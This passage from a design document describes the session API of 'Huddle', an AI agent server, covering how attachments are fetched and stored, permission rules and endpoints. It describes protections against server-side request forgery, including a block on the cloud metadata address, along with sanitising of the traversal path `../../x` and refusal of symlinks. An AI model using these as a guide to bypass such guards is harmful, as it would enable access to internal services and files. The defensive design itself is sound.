  driver lists pods labelled `huddle-go/session=<session id>` that have
  not succeeded or failed, Terminating ones included). If there is one, such
  as a pod whose delete failed or an old API's during a rollout, it gives
  the claim back (`UnclaimSession`, generation included) and answers
  409 to try again; a failed listing answers 503. The refusal is logged at
  warn with the session id and the blocking pod names (`harnesses`).
  The Kubernetes driver also deletes a stopped pod again on every poll until
  the delete takes, so a failed delete does not leave the pod running. A
  leftover pod nothing is watching any more (one a previous server left, if
  the startup Cleanup failed) blocks resume of its session until it is
  removed, by the next server start or by hand with `kubectl delete pod
  <name> -n huddle-go-agents`.
- **Ending while a message arrives.** A message that reaches a session
  as it is ending waits for it to write its final status, then resumes it if
  that status is resumable.
- **Local driver.** The local driver does not mount project volumes, so a
  non-scratch launch there runs in the server's working directory with
  whatever `CLAUDE_CONFIG_DIR` the spec's env gives it; resume across launches
  works there only if both stay the same.

## Attachments

A message may carry attachments of any type, by reference (IMM-2220): the
create and the send body take `attachments`, a list of
`{url, media_type?, name?}` or, for a file of the project's own files,
`{project_path, media_type?, name?}` (IMM-2432, below), at most 20. Each message then shows its
`attachments` as fetched: the URL without its query string or fragment, the
name, the type Huddle settled on (`media_type`), the type sniffed from the
bytes (`sniffed_media_type`), the type the caller gave
(`declared_media_type`, absent when none) and the size. Code is in
`server/sessionattachments.go`.

**When.** Huddle fetches every attachment when it accepts the message, not
when its turn starts. A queued message never expires (IMM-2209), so a
presigned URL could expire first. The request waits for the fetches, so a
send with attachments answers after them.

**Where from.** Only from an origin the instance allows:

- `HUDDLE_ATTACHMENT_ORIGINS` (`attachment_origins`) is a comma separated
  list of `scheme://host[:port]`, https, or http for an in-cluster store.
  Empty, the default, refuses every attachment with 422.
- An origin not on the list is a 422 at send and is never fetched.
- The address check runs after DNS resolution, in the dialer's `Control`,
  so a name that resolves to a loopback, private, link-local (the metadata
  address 169.254.169.254 among them), CGNAT or otherwise non-public
  address is refused, whichever of its addresses is tried. IPv6 forms that
  embed an IPv4 address are refused too: IPv4-mapped (checked as the IPv4
  address), IPv4-compatible (`::a.b.c.d`), NAT64 (`64:ff9b::/96`), 6to4
  (`2002::/16`) and Teredo (`2001::/32`).
  `HUDDLE_ATTACHMENT_PRIVATE_CIDRS` (`attachment_private_cidrs`) lists the
  networks that may be reached anyway, such as an in-cluster store's
  service range; it needs `HUDDLE_ATTACHMENT_ORIGINS`. These networks apply
  to every allowed origin, not to one each: an allowed origin whose name
  resolves into one of them is fetched.
- The fetch uses no proxy, follows at most 3 redirects, each only to an
  allowed origin, and sends no credentials.
- The allow-list is per instance. A per-project list was left out.

**By project path (IMM-2432).** An attachment may name a file of the
session's project instead of a URL: `project_path`, such as
`chat_attachments/<id>/<file name>` where the UI stages an upload through
the files write routes (`POST .../files/content?path=...&parents=true`,
IMM-2427). The naming scheme for the UI (IMM-2433) is one folder per upload
named by a fresh `crypto.randomUUID()`, holding the file under its own name:
two uploads never collide (the POST would answer 409 and never overwrite
anyway), the name the agent sees is the original, and nothing here depends
on the scheme, since the API takes any path the sender can read. Exactly one of `url` and
`project_path` is given. The API reads the file through the files broker
(`files/brokerclient`, the read side of IMM-2425, `docs/files-broker.md`),
never by URL, when it accepts the message, like a fetched attachment: the
same caps (20 MiB a file, 32 MiB a message, a 64 MiB queue), sniffing,
inline or file delivery and retention. The harness still copies the bytes
into `attachments/<prompt_id>/<name>` as for any file attachment, and the
name defaults to the path's last segment. What it checks:

- **Permission.** The sender must hold `ProjectFiles: Read` in the
  session's project, checked in the handler against the same
  authorizer the guard uses (the project's, its organization's and the
  global domain), else 403 before the broker is asked. It fails closed with
  no authorizer. A project token holds it only through its role, and neither
  token role (Agent Client, Project Agent Client) grants `ProjectFiles`
  today, so a token cannot attach a project file until a role does.
- **The path.** Relative to the project's folder, at most 4096 bytes, no
  leading or trailing slash, no empty, `.` or `..` segment, no control
  character or backslash: else 422 at `body.attachments[i]` with no broker
  call. The broker confines every path to the project's folder as well.
- **The read.** A missing file, a directory, an empty file and a file over
  20 MiB are 422 naming the attachment. The files service not configured is
  503; busy, unreachable or failing is 502. Nothing is kept for a refused
  send.
- **The record.** The message's stored attachment carries `project_path`
  (and no `url`) in `session_messages.attachments`, a jsonb list, so
  no table or migration changes: older messages have no `project_path` and
  read as before. `ConversationAttachment.project_path` is the link the log
  shows; the UI turns it into a link to the file in the Files tab. The
  message holds the bytes as read at accept time, so moving, replacing or
  deleting the file later leaves the message as sent and the link may then
  be stale.
- **Idempotency.** `project_path` is part of a keyed request's hash, so a
  repeat names the same paths; a request with only URLs hashes as before.

**Unsent drafts (IMM-2596).** The text of an unsent follow-up is kept per user and per session, and the new-session form's first message per user and project, in this browser's `localStorage` under `huddle.drafts.v1` (`ui/src/lib/drafts.ts`). A follow-up draft's entry is keyed `<user>/s/<session id>` since IMM-2662; it was `<user>/c/<id>` before, so a draft saved earlier is still read from the old key, moved to the new one on the next save, and dropped from both when it is sent or the session is deleted; nothing goes to the server and nothing syncs between devices. A draft is saved 400ms after the last keystroke, when the session is left (another session, the list) and when the page is hidden or closed, and restored, cursor at the end, when the session is opened again, after a reload too. It is dropped when the message is sent or the session started successfully (a failed send keeps it, and a send that finishes after you left drops the copy saved on leaving, unless you typed something else since), and when the text is emptied. Bounds: a draft is cut at 20000 characters, drafts older than 30 days are forgotten and only the 50 most recent are kept. Every storage access is in try/catch, so a blocked or full store just means nothing is remembered. **Attachments are not kept:** files picked from the device are staged on the server and discarded when the session is left, so only the text comes back. With no signed-in user id nothing is kept. Deleting a session from Activity (`ui/src/lib/bulkActions.ts`) drops its draft for every user of the browser (`dropSessionDrafts`); the Delete queued button deletes in bulk without naming ids, so a deleted queued session's draft there ages out by the bounds above.

**The composer (IMM-2433).** A paperclip inside the message field (the new-session form and the follow-up box) opens a multi-file picker; files dropped anywhere on the Chat tab are added too: to the follow-up box while the open session takes messages, else to the new-session form. Each file uploads at once, to `chat_attachments/<uuid>/<name>` with `parents=true` (`ui/src/lib/components/sessions/attachmentTray.svelte.ts`), and shows as a thumbnail (an image preview by object URL, revoked when it goes, else an icon with name and size) with a busy state, an error with Retry, and Remove. Send is disabled while any upload is in flight or failed. The caps are checked in the browser first (20 MiB a file, 32 MiB and 20 files a message, a name of 255 bytes), with text naming the file; a 503 from the files broker reads "File storage is not available right now". Removing a pending file deletes its staged folder, best effort (it needs `ProjectFiles: Delete`; without it the folder stays). A sent file is never deleted: the log links to it. The send names each file by `project_path` only (the server sniffs the type). Abandoned drafts that were never removed leave their staged files behind.

**Caps.** At most 20 attachments, 20 MiB each and 32 MiB per message, a
URL of at most 4096 bytes and a name of at most 255 bytes with no control
characters. One fetch has 30 seconds, all of a message's 90. Too many, too
large, an empty file, a host that answers other than 200 and a refused
address or redirect are 422; a host that cannot be reached, times out or
answers 5xx is 502. Nothing is kept for a refused send.

Two caps depend on delivery and on the session:

- The attachments of one message that would go inline (images and PDFs of
  at most 3,750,000 bytes, on a model that takes them, see *What a model takes*) may
  come to at most 20 MiB, so their base64 (about 27 MB) stays within the
  Messages API's 32 MB request; more is a 422 naming the attachment that
  crossed it. A model call carries the whole history, so inline blocks
  from earlier turns count toward that request too: many large images
  across turns can still exceed it, and then the model call fails with
  the provider's request-too-large error and so does the turn (its
  `error` says so). Send large images as files (a provider with
  a model that takes no images), or start a new session, when that
  happens.
- The attachments a session keeps for its queued messages may come to
  at most 64 MiB: a run holds a queued message's bytes in memory until it
  sends it, and a resume reads all of them at once. A send that would take
  it over is a 409; send it again once the queued messages have gone to the
  agent. 409 rather than 422, because the same message is accepted later.
  (Concurrent sends each check before storing, so they can overshoot by a
  message each.)

**Unattended sessions.** An unattended session's agent has no
tools, so it cannot read a file. Any attachment that would be delivered as
a file (a type other than an image or a PDF, one too large to go inline,
or an image or PDF on a model that takes none) is a 422
at send naming the attachment, on the create and on a follow-up.

**Types.** Huddle sniffs every attachment's type with
`http.DetectContentType`, plus magic numbers for 7z, xz, bzip2, zstd and
SQLite, where that answers `application/octet-stream` or `text/plain`.
Images (PNG, JPEG, WebP, GIF) and PDFs are treated specially, because they
can go to the model as content blocks: for those the sniffed type wins, and
a `media_type` that disagrees with such bytes, or that names one of these
types for other bytes, is a 422. For any other type the given `media_type`
is used, else the sniffed one. `application/octet-stream` given claims
nothing. There is no media-type deny list.

**Delivery.** The harness says in its Hello which types it delivers inline
(`inline_media_types`) and whether it writes files (`attachment_files`);
`docs/harness-contract.md` has the fields. At dispatch Huddle marks each
attachment:

- **Inline** when the harness lists its type, the session's model takes
  that type (*What a model takes* below), and it is at most 3,750,000 bytes (an
  image's base64 must fit the Messages API's 5 MiB). The Claude harness
  gives an image to the model as an image block and a PDF as a document
  block, after the text.
- **A file** otherwise. The harness writes it into the session's working
  directory at `attachments/<prompt_id>/<name>`, the prompt id and the name
  sanitised so the path never leaves the directory (`../../x` becomes
  `x`), the names made unique within the message (`a.txt`, `2-a.txt`), and
  appends a note to the message naming each file's path, type and size,
  once each, so the agent can read it with its tools. It follows no
  symlink: a symlink at `attachments/`, at `attachments/<prompt_id>/` or
  at a file's path (the agent can make one, and prompt ids are
  predictable) fails the turn instead, deleting any of the message's
  files already written, and each file is created with
  `O_NOFOLLOW`. A regular file already at the path, as when a resume
  delivers the message again, is replaced.
- A message with an attachment its harness can deliver neither way (an
  older harness that says neither field) is never sent: the session
  fails, since that harness would drop the attachment and answer the text
  alone. Capabilities are known only after Hello, so this is a failure at
  dispatch, not a 422 at send. The Claude harness always writes files, so
  it never happens with it.

**What a model takes (IMM-2718).** Whether an image or a PDF goes to the
model as a content block is a fact about the (provider, model), detected
rather than set by hand; the provider form's "Inline image and PDF
attachments" checkbox is gone. Huddle keeps one answer per (provider, model)
in `provider_model_capabilities` (migration 000039): `images` and `pdfs`, each
`yes`, `no` or `unknown`, with where it came from (`detected` or `error`) and
when. Detection is per kind (`server/modelcaps.go`), and it never makes a
live model call:

- `anthropic_api_key`: yes and yes, fixed. `deepseek`: no and no, fixed.
- `litellm`: `GET /model/info`, `model_info.supports_vision` and
  `supports_pdf_input` (absent or null is unknown; a model under several
  deployments is yes when any is).
- `ollama`: `POST /api/show`, `capabilities` holding `vision` is images yes,
  else no; a reply with no `capabilities` (an older Ollama) is unknown. PDFs
  no.
- `openai_compatible`: `GET /running` tells llama-swap, whose
  `/upstream/<model>/props` is read **only for a model `/running` lists as
  ready**, since asking for any other would load it and swap the GPU; a
  model not running is unknown, and is learned when it is first used. With
  no `/running` it is a plain llama-server and `GET /props` is read.
  `modalities.vision` is images yes or no, PDFs no. Anything else answering
  (or nothing) is unknown.

An answer is stored only when it is known, so an unknown one is asked again
at the next use, not cached. Detection runs (a) when a message with
attachments is sent to a model nothing is stored for, bounded to a few
seconds, (b) on `GET /api/v1/orgs/{org}/providers/{id}/models?detect=true`,
which the provider's edit page calls and which stores what it learns and
keeps a detected answer for a model that now reads unknown (an answer learned from an error is cleared instead, so a false no is recoverable), and (c) never in
a loop. Saving a provider with a new base URL or credential drops what was
stored. The provider page shows each model's images and PDFs read-only. A
project's providers list (`GET .../projects/{p}/providers`) carries the
stored answer as `model_capabilities` beside `models`, never probing, and
the composer notes an attached image or PDF that its model cannot read.

**Delivery from the answer.** A `yes` sends a block, a `no` never does (the
attachment goes as a file, and an unattended session refuses it, as for any
file), and `unknown` follows `providers.inline_attachments` (migration
000026), which stays as a hidden override for exactly that case: true by
default for `anthropic_api_key`, false for every other kind, never shown in
the UI, and still settable by PATCH. A known no wins over a true override.
The choice made at launch reads the stored answer only. **Gating, as built:**
an image on a model that takes none is not blocked; it goes as a file in the
working directory (the existing path), and the composer says so under the
thumbnails.

**Learning from an error (IMM-2719).** `ProviderAPI.MarkModelNoImages(ctx,
providerID, model)` records that a model takes no images (`source` `error`),
for the harness error mapper to call when a turn fails with a capability
error; the next message with an image on that model goes as a file. A
refresh drops it (or replaces it, when the model is detected), and a save of the provider
drops it.

**Folding.** A message with attachments is never folded into a running
turn. The server holds it back, and every message behind it, until no turn
is open, and the harness does the same, so it runs as a turn of its own.

**Retention.** The fetched bytes are kept in Postgres, in
`session_attachments`, until no queued message needs them, then
deleted: after a flush that took a message in or completed one, when a run
ends, and in the startup sweep across all sessions. A send refused
after the fetch deletes its own at once, unless a run may already have
taken the message (the request gave up waiting after handing it over), and
never one a stored message names. One no message names (a refused send
whose delete failed, or a message whose write failed) is deleted once it
is an hour old, at the first of those sweeps after that. A message's `attachments` row data (the references,
never the bytes) stays.

**Resume.** A message still queued when its run ended is sent on the
resume with its bytes, read back from `session_attachments`, all of
the queued messages' at once (bounded by the 64 MiB cap above). One whose
bytes are gone fails without being sent. A message the agent already took
in is not re-sent. Its inline blocks are in the SDK transcript, which the
resume replays (that the CLI keeps image and document blocks across a
resume is unverified against a live model), and its files are in the
working directory.

**Files are not cleaned up.** The working directory is the project's files
claim, so `attachments/` there persists across sessions, like any file
the agent writes. Delete it by hand or through the project's file tools
when it is no longer wanted.

**Scrubbing.** A URL's query string (where a presigned URL keeps its
signature) and fragment are never stored, logged, emitted or answered: the
reference kept is scheme, host and path. An error about a fetch names the
attachment by index and never quotes its URL.

**Not done.** Inline base64 attachments (bytes in the request body rather
than a URL) are a possible follow-up.

## The /sessions paths (IMM-2661)

Every route below is served at `/api/v1/projects/{projectID}/sessions`, with `sessionID` for the path parameter, and the JSON says session: `session` for a body's single session (create, get, rename, stop, resume, restart, dismiss), `sessions` for the list, `undelivered_sessions` for always-allow's list, and on the event stream's `state=true` frames `event: session` with `{"session":...,"view":...}`. The permission is still `AgentConversations`, a stored RBAC name that is not renamed.

**Deprecated aliases.** The old `/api/v1/projects/{projectID}/conversations/{conversationID}...` paths still work, answer what they always did (`conversation`, `conversations`, `undelivered_conversations`, `event: conversation`) and are marked deprecated in the OpenAPI document, until IMM-2666 removes them. Stored events are sent as stored on both.

Not under `/conversations`, so they have no `/sessions` twin. Since IMM-2662 each sends its session name next to the old key, with the same value (IMM-2666 removes the old keys): `GET /activity` sends `parent_session_id` next to `parent_conversation_id`; `GET /requests` sends `session_id` next to `conversation_id` on every item and takes a `session_id` query parameter next to `conversation_id` (both given and different is 422; `/activity` has its own, older `session_id` filter, a different route, so there is no clash); `GET /session-invitations` sends `session_id` next to `conversation_id`; and `DELETE .../permission-rules/{ruleID}` sends `stopped_sessions` next to `stopped_conversations`. The UI and the Go client use the `/sessions` paths and read the new key first and the old one when it is missing.

How it works: one handler serves both (`server/sessionsalias.go`). A `/sessions` route's input and output types are copies of the old ones that differ only in a tag (`server/sessionsalias_types.go`), so a value converts to the old type; a test pins that they differ in nothing else. `RegisterSessionAliases` refuses a route under `/sessions` that has no entry in `sessionAliases`. The stream's re-authorization router has a route at the `/sessions` stream path too, or a re-check would answer 404 and end the stream.

## Endpoints

`server/sessions.go` (IMM-2107) serves the runner as `SessionAPI`,
registered in `cmd/huddle-go/routes.go`. Every route below is project-scoped, so the
guard checks its permission in the domain of the project the path names
(`server/authz.go`); a global binding passes too. A session is only found
through its own project: an id from another project answers 404, the same as
one that does not exist. Paths are relative to the API base.
`SessionAPI` also serves one route that is not project-scoped, the
Activity listing `GET /api/v1/activity` (IMM-2153): any signed-in user may
call it and it lists only the projects the caller reads sessions in
(IMM-2251). It is not listed below, see `docs/activity.md`.

A project token (`Authorization: Bearer hgo_...`, `docs/project-tokens.md`)
may call every route below in its own project and no other. An Agent Client
token (the default) reaches only the sessions it started: others answer
404 and its list holds only its own. A Project Agent Client token reaches all. A session's
`created_by`, and each message's, is the sender: a user's OIDC subject or
`token:<name>`.

`{projectID}` on every route is the project's id or its slug (IMM-2179). The
guard resolves a slug to the id in one place (`guard.projectRef`,
`server/authz.go`) and hands every handler the id, so the two are
interchangeable; a value that parses as a uuid is always an id. An unknown
slug is answered as an unknown id is: 403 (since IMM-2254 no global role
holds a project permission, so nobody gets a 404 for it).

A project slug is unique within its organization, not across the
instance, so a slug in a path is resolved in exactly one organization, and
never by searching the others (IMM-2184). The organization is, in order:

1. the one the request names: the `Huddle-Organization` header or the
   `organization` query parameter, by id or slug. Both sent and naming
   different organizations is 400. Naming an organization the caller cannot
   reach answers exactly as naming one that does not exist: the slug finds
   nothing the caller may see.
2. for a project token, its own project's organization. A slug only another
   organization has is the token's usual 403, never anything that says the
   slug exists elsewhere.
3. for a signed-in user, the instance's only organization, or else the only
   one the user can reach (`Projects: Read` in it or in one of its
   projects). Any other count, none reachable or several, makes a slug a
   400 asking for the organization; the guard never guesses.

A project id works in any organization context. If the request names an
organization and the id's project is in another, it is treated as a project
that does not exist: 403 for everyone, because the check is made in the
global domain alone and no global role holds a project permission since
IMM-2254 (a binding in the project or its organization does not count). Because a
slug is looked up only in its own organization, another organization
creating a project with the same slug changes nothing for this one.

| method and path | permission | does |
|---|---|---|
| `POST /api/v1/projects/{projectID}/sessions` | `AgentConversations: Create` | starts a session; 201 |
| `GET /api/v1/projects/{projectID}/providers` | `AgentConversations: Create` | what a session in the project may use, and its default (IMM-2180) |
| `GET /api/v1/projects/{projectID}/sessions` | `AgentConversations: Read` | the project's sessions, newest first by `updated_at`; `limit` (default 50, at most 200), `status` (one of running, queued, idle, stopped, failed, interrupted; omitted for every status, matched against the stored status, so a row whose live status differs for a moment is listed under the stored one), and `cursor`: the `next_cursor` of the previous page, present only while rows follow. The cursor is a keyset on `(updated_at, id)`: a walk of pages through it never returns a row twice, but a row whose `updated_at` moves while it sits on a later page (a session that gets a message) can be skipped by that walk, since it moves ahead of the cursor. `offset` still works on its own for existing callers, but repeats or skips rows while sessions change; `offset` with `cursor` is a 422 |
| `GET .../sessions/{sessionID}` | `AgentConversations: Read` | the session, its messages and, while it is in flight here, the live agent tree (`view`); `since=<prompt_id>` returns only the messages from that one on (IMM-2456, see below). The session carries `context` (its latest context fill) and `compacting` (IMM-2455, see Context fill and compact) |
| `POST .../sessions/{sessionID}/messages` | `AgentMessages: Create` | a follow-up message, resuming an ended `idle` or `interrupted` session; 202 |
| `GET .../sessions/{sessionID}/events` | `AgentMessages: Read` | the stored events after `after_seq` (default 0), a page cut at a 2 MiB byte budget (IMM-2409: stops before the event that would pass it, always holds at least one, `has_more` true when cut or when it holds `limit` events, so keep paging from `next_after_seq`), `limit` (default 500, at most 1000) per page; resume from `next_after_seq`. With `before_seq` and `window_seconds` it is the backward read of recent history first (IMM-2585, see Recent history first) |
| `GET .../sessions/{sessionID}/events/stream` | `AgentMessages: Read` | the same events as server-sent events, the backlog then each new event as it is stored (IMM-2407, see Event stream); project tokens included, `ReadOwn` callers see their own sessions only |
| `POST .../sessions/{sessionID}/stop` | `AgentMessages: Create` | stops the harness, waits for the final status and answers the session; one with no run anywhere, stored `idle` or `interrupted`, is marked stopped; 409 "the conversation has ended" once stopped or failed, 409 with "try again" while in flight on another server (IMM-2466, see Stop with no run) |
| `POST .../sessions/{sessionID}/dismiss` | `AgentMessages: Create` | moves a failed or interrupted session out of the Sessions list (IMM-2618, see Dismiss above); idempotent; 409 for any other status |
| `POST .../sessions/{sessionID}/resume` | `AgentMessages: Create` | reopens a session a person stopped (IMM-2552): `stopped` goes back to `idle` with no harness up, the state an shutdown between turns leaves, so the next message relaunches it through the ordinary resume and the agent picks up from its SDK transcript (the project's sessions volume keeps it, keyed by the session id). It launches nothing itself: a launch with nothing to send never arms its idle timer. One atomic write fenced on the status, the generation read and not single-reply, taking the next generation, so of two racing requests one writes and the other answers the row as it is now. Idempotent: a session already open (idle, interrupted, running, queued) is answered 200 as it is. The earlier summary is kept with `end_reason` cleared. 404 for an unknown id or another project's; 409 for a failed session (failed stays failed) and a single-reply one, or when another request changed it meanwhile; messages queued when it stopped were unqueued by the stop and stay unsent |
| `POST .../sessions/{sessionID}/compact` | `AgentMessages: Create` | compacts the agent's context now (IMM-2455, see Context fill and compact); 202 with `request_id`, `requested_by`, `requested_at`; 409 unless idle and running here, 501 when the harness cannot compact on request |
| `POST .../sessions/{sessionID}/agents/{agentID}/dismiss` | `AgentMessages: Create` | dismisses a finished sub-agent from the live Agents list for good (IMM-2625): the hub's state tree retires it now, as the 10 minute sweep would (IMM-2584), and a harness snapshot that still lists it does not bring it back; held for the life of the run, so it survives a reload and shows the same on every device; the stream keeps its events; 200 with `agent_id`; 404 when the tree no longer holds it, 409 when it has not finished, is the main agent or has a running agent below it, or the run is not here, 501 when the session cannot retire an agent (`server/sessionagentdismiss.go`). The Agents dialog lists no STOPPED sub-agent (a running child of one attaches to the nearest agent that is listed), lists a FAILED one with a Dismiss button, and its "N agents running" count is the running agents of that tree (`shownAgents`, `dismissable` in `sessionState.ts`). Each card says what the agent is doing in words, never an enum name (IMM-2636, `agentLook` in `ui/src/lib/agentLabel.ts`, which also gives the colour): Thinking, Running <tool>, Waiting on <sub-agent> (an Agent or Task call, named by the child whose `parent_tool_call_id` is the call), Waiting for you (amber), Compacting, Retrying, Working (nothing reported), Idle, Finished, Failed; an IDLE agent with a WORKING or AWAITING_PERMISSION descendant reads "Waiting on <child>" in the working colour, main included (the count already walks through idle parents); the label truncates with an ellipsis and carries the full text as its title. Each agent row there has an Open button (IMM-2637): it adds a tab to the session's stream window beside Main (the first and default tab, never closable) and closes the dialog; a sub-agent tab has a close button; the tab renders the same `SessionStream` over the existing event stream filtered by `agent_event.agent_id` (`eventsOfAgent`, no new storage and no new request), so it appends live while the agent runs and keeps its history after the agent is dismissed or swept; opening the main agent selects Main; tabs live in the page only (a reload or another session starts on Main); on a phone the tab bar scrolls sideways inside itself, the page does not (`AgentTabBar.svelte`, `agentTabs.ts`, `SessionThread.svelte`) |
| `POST .../sessions/{sessionID}/cancel-turn` | `AgentMessages: Create` | cuts the running turn short and keeps the session and its harness (IMM-2452, see Cancel turn); optional `turn_id` query; 202 with `turn_id`, `cancelled_by`, `cancelled_at`; 409 when no turn is running, 501 when the harness cannot interrupt a turn |
| `DELETE .../sessions/{sessionID}` | `AgentConversations: Delete` | deletes the session with its messages, events and attachment records, stopping it first when it is in flight here; 204, 404, 409 while in flight on another server or while a harness of it is still up with no run here, 503 when the stop or the harness check cannot finish (IMM-2449, see Delete) |
| `DELETE /api/v1/projects/{projectID}/sessions?status=...` | `AgentConversations: Delete` | deletes the oldest `limit` (1 to 100, required unless `dry_run`) of the project's sessions in the statuses named (`queued` clears the project's queue); `dry_run=true` deletes nothing; 422 without `limit` on a real delete, 503 when the harnesses cannot be listed; 200 with `matched`, `deleted`, `skipped`, `stopped_ids` and `has_more` (IMM-2449) |
| `POST .../sessions/{sessionID}/permissions/{requestID}` | `PermissionPrompts: Answer` | allows or denies a tool call the agent is holding (IMM-2011); 200, 409 when it is not pending, or 503 when the decision was not delivered and the request is still pending |
| `POST .../sessions/{sessionID}/permissions/{requestID}/always-allow` | `PermissionRules: Create` and `PermissionPrompts: Answer` | allows the held call and stores a rule for the whole project (IMM-2417, see Always allow); 200 with the rule and `undelivered_sessions`, 403 without Answer, 422 when the rule is not on offer or may not be stored, 409 when the request is not pending (nothing is stored; if another answer lands between the check and the send, the 409 says the rule was stored) or the harness takes no project rules |
| `POST /api/v1/projects/{projectID}/permission-rules` | `PermissionRules: Create` | adds a rule from project settings (IMM-2900), body `tool_name` and optional `rule_content`, with no prompt to answer; 201 with the rule and `undelivered_conversations`; running sessions of the project (and the sub-agents they dispatch, which share the harness) get the new list at once, so the next matching call runs unasked. The rule passes the gate Always allow on a prompt does (`validateAlwaysAllow`): 422 for a Bash rule with a wildcard, pipe or separator, a WebFetch rule that is not `domain:<host>`, a personal (`mcp__my_`) or Huddle Mail tool, an MCP wildcard or whole-server rule, and an MCP rule for a server the project lacks. An empty `rule_content` is a whole-tool rule and is accepted for any other tool (IMM-2904). A rule the project already has is returned as it was. Every token is refused |
| `GET /api/v1/projects/{projectID}/permission-rules` | `PermissionRules: Read` | the project's EFFECTIVE always-allow rules, oldest first (IMM-2417, IMM-2906): its own, its organization's and the install's, a rule held at two tiers listed once at the narrowest, each with `tier` and `switched_off` |
| `DELETE /api/v1/projects/{projectID}/permission-rules/{ruleID}` | `PermissionRules: Delete` | deletes a rule and gives every running session of the project the new list at once; 200 with `stopped_sessions` (and `stopped_conversations`, the same list, until IMM-2666) (the running sessions whose harness could not be told after retries, which are stopped so a deleted rule never keeps allowing), 404 for a rule the project does not have (IMM-2417) |
| `PUT /api/v1/projects/{projectID}/permission-rules/{ruleID}/override` | `PermissionRules: Delete` | switches an inherited (organization or install) rule off for the project (IMM-2906); 404 for the project's own rule, a rule another tier's copy hides, another organization's rule or an unknown id; idempotent; only a change is audited (kind `permission_rule`, `disable`); answers the rule with `switched_off` true |
| `DELETE /api/v1/projects/{projectID}/permission-rules/{ruleID}/override` | `PermissionRules: Delete` | switches it back on (audit `enable`); idempotent |
| `GET`, `POST /api/v1/orgs/{orgID}/permission-rules` and `DELETE .../{ruleID}` | `OrganizationPermissionRules: Read`, `Create`, `Delete` in the organization (an Organization Admin or Owner) | the organization's rules for all its projects (IMM-2906); a create runs the project's `validateAlwaysAllow` (422) and, for an MCP tool, needs a server registered for the organization or the install (422); a rule the organization already has is returned as it was; audit kind `permission_rule` in the organization's audit (`create`, `delete`); the install organization's id is 404 |
| `GET`, `POST /api/v1/admin/permission-rules` and `DELETE .../{ruleID}` | `InstallPermissionRules: Read`, `Create`, `Delete` (the global Admin) | the installation's rules for every project (IMM-2906), checked as the organization's, an MCP rule needing an install server; audit in the instance's audit |
| UI (IMM-2908) | the same routes | one list and add form (`ui/src/lib/components/ProjectPermissionRules.svelte`, parameterised by `scope`) serves the project's Permissions section, the organization's Permissions tab (shown on `OrganizationPermissionRules`, an Organization Admin or Owner) and the Admin page's Permissions tab (global Admin). A tier shows its own rules with Delete and the empty-pattern note; the project shows inherited rules with their tier and a "Use in this project" switch (PUT or DELETE `.../override`), switched-off rules dimmed and labelled. The API decides, so a 403 or 422 is shown as the server's text |
| `POST .../sessions/{sessionID}/questions/{requestID}` | `AgentMessages: Create` | answers the questions an agent is holding (IMM-2015); 200, 422 when an answer does not fit its question, 409 when it is not pending, or 503 when the answer was not delivered and the question is still pending |

**Reading from a message on (IMM-2456).** `GET .../sessions/{sessionID}?since=<prompt_id>`
returns only the messages from the one with that `prompt_id` (what a send
answers) on, in order, that message first. Everything else in the response
(`session`, `view`) is as without it, so a poll for one turn's reply
still sees the status that says the session ended first. The cursor is
a message, not a time, so clock skew cannot drop one. A `prompt_id` that
names no message of this session, a mistyped one or another
session's, is a 422 whose field error is at `query.since`, never an
empty list, which a poll would read as "not yet". Without `since` the
response is unchanged. A stored session's messages are cut in SQL
(`ListSessionMessagesSince`), not after loading the history; one in
flight here holds its messages in memory and is cut there. A server older
than the parameter ignores it and returns every message, which a caller
looking its message up by `prompt_id` handles the same.

**Create.** The body is `{provider_id?, model?, message, harness?, title?}`
(and `single_reply?`, `unattended?`, `output_schema?` and `idempotency_key?`,
below, and `image_id?`, the harness image, IMM-2483: see
`docs/harness-images.md`, *A session's image*)
(both optional only with a project default; see *The project default*);
`harness` defaults to `claude-agent-sdk`. `provider_id` takes the
provider's id or its name (names are unique within an organization;
IMM-2179), so a token, which
cannot list providers, can name one; a value that parses as a uuid is an
id, and an unknown name is the same 422 as an unknown id
(`SessionAPI.providerRef`). A provider of another organization than
the project's, by id or by name, is that same 422 (IMM-2239: the provider
queries take the project's organization, and `HarnessPlanner.plan` takes it as an
argument). A provider the project's
`allowed_providers` leaves out is that same 422 `no such provider`, checked
before anything reads the provider (`providerListed`), so a caller cannot
tell it from one that does not exist. Provider names shaped like a uuid are
refused at create and PATCH, so every name can be used. The checks are the planner's
(`HarnessPlanner.plan`: a harness this server can start, a stored provider, a model
the provider allows) plus the project's own `allowed_providers`
(`db.ProjectModelAllowed`). An unknown project is 404; a bad provider or model
or a blank message is 422; a server that cannot launch harnesses is 503. The
answer comes at once with the session `running` and, beside it as
`message`, the first message as stored (IMM-2198): `n` 1, its `prompt_id`
(`conv-<session id>-1`, which the turn that answers it carries),
`queued` true and its `output_schema`. The message is recorded before the
harness launches (`launchSession`), so the answer cannot race Hello; it
is sent once the harness says Hello. The UI reads only `session`.

**The default title (IMM-2712).** A `title` that is absent, or blank after trimming, is the project's name. Each control
character in it (a newline, a tab, a NUL) becomes a space and runs of whitespace collapse to one space (`singleLine`), so
`Acme` then `Board` on two lines is stored as `Acme Board`. The result is cut to 200 characters and then must pass the
rename rules (`defaultSessionTitle`). A given title is kept, trimmed. A project name with nothing usable in it leaves the
session untitled. Existing untitled sessions are not backfilled. Renaming a project does not retitle its existing
sessions. A dispatched sub-agent is never untitled: it keeps its title from the dispatch (IMM-3101: the agent type and the
prompt's first line, `coder: IMM-3097 parent tools`; the first line alone with no agent type, the agent type alone with an
empty prompt, else `Sub-agent`; control characters become spaces and the title is cut to 80 characters).

**The project default (IMM-2180).** A project may have a default provider
and model (`projects.default_provider_id` and `default_model`, migration
000014), set with `PATCH /api/v1/projects/{projectID}` and
`{"default": {"provider_id": "<name or id>", "model": "<model>"}}`, or
`{"default": null}` to clear it, and in the project's settings
(`ProjectDefault.svelte`). `provider_id` and `model` on create are then
optional (`createChoice`):

| sent | uses |
|---|---|
| both | those |
| neither (or both empty) | the default provider and model |
| `model` only | that model on the default provider |
| `provider_id` only | 422 `model is required when provider_id is given` |

With no default, leaving `provider_id` out is 422 `the project has no
default provider and model: pass provider_id and model, or set a project
default`. The default goes through every check a named provider and model
do, so one the project may no longer use is refused, prefixed with which
part came from it: `the project's default provider and model are no longer
allowed: ...` when both did, `using the project's default provider: ...`
when only the provider did, followed by the same reason a named one gets
(`no such provider` for a provider `allowed_providers` now leaves out, so
the default leaks nothing either). Only those refusals are prefixed (the
errors marked `refusedChoice`: no such provider, or a model the provider or
project does not allow); an error about how the server or the provider is
set up, such as a missing credential or base URL, keeps its plain text.
Deleting the default provider sets
